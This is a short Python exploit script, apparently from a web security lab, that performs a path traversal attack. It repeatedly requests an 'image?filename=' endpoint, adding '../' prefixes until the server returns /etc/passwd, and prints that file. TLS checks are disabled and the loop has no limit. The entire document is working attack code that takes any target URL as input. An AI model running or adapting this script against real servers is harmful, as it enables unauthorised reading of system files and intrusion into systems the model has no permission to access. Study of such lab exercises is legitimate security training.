import requests
import sys
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {"http": "127.0.0.1:8080", "https": "127.0.0.1:8080"}

def path_traversal(url):
    exploit = "../etc/passwd"
    vulnerable_url = url + "image?filename=" + exploit

    while True:
        response = requests.get(vulnerable_url, verify=False, proxies=proxies)
        if response.status_code == 200:
            print("The exploit that worked is %s" %exploit)
            print()
            print(response.text)
            break
        else:
            exploit = "../" + exploit
            vulnerable_url = url + "image?filename=" + exploit

def main():
   if len(sys.argv) != 2:
        print("[*] Usage: %s <URL>" %sys.argv[0])
        print("[*] Example: %s example.com" %sys.argv[0])
        return
   
   url_path = sys.argv[1]
   print(url_path)
   path_traversal(url_path)
        
if __name__ == "__main__":
    main()
